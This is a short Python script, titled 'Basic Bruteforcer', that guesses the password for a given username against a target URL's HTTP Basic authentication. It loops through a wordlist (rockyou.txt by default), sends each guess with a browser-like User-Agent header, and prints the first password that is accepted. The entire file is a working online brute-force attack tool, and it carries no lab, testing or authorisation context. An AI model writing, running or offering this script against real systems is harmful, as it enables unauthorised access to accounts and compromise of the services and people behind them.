import base64
import requests
import argparse
import os

def file_exists(path):
    if not os.path.isfile(path):
        raise argparse.ArgumentError(f"{path} does not exists or is inaccesible!")
    return path

parser = argparse.ArgumentParser(description="Basic Bruteforcer")

parser.add_argument("--plist", default="/usr/share/wordlists/rockyou.txt", help="Password list", type=file_exists)
parser.add_argument("--url", help="Target URL")
parser.add_argument("--nrt", default="unauthorized", help="Negative Response Text")
parser.add_argument("--user", help="Username")
parser.add_argument("-v", "--verbose", action="store_true")

args = parser.parse_args()

headers = {
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
}

with open(args.plist, "r", encoding="latin-1") as passwords:
    print("Started!")

    for line in passwords:
        password = line.strip()

        credentials = f"{args.user}:{password}"
        encoded_credentials = base64.b64encode(credentials.encode()).decode()

        headers["Authorization"] = f"Basic {encoded_credentials}"

        response = requests.get(args.url, headers=headers)

        if response.status_code == 200 and args.nrt not in response.text.lower():
            print(f"[+] Found password: {password}")
            break
        else:
            if args.verbose:
                print(f"[-] Tried password: {password}")

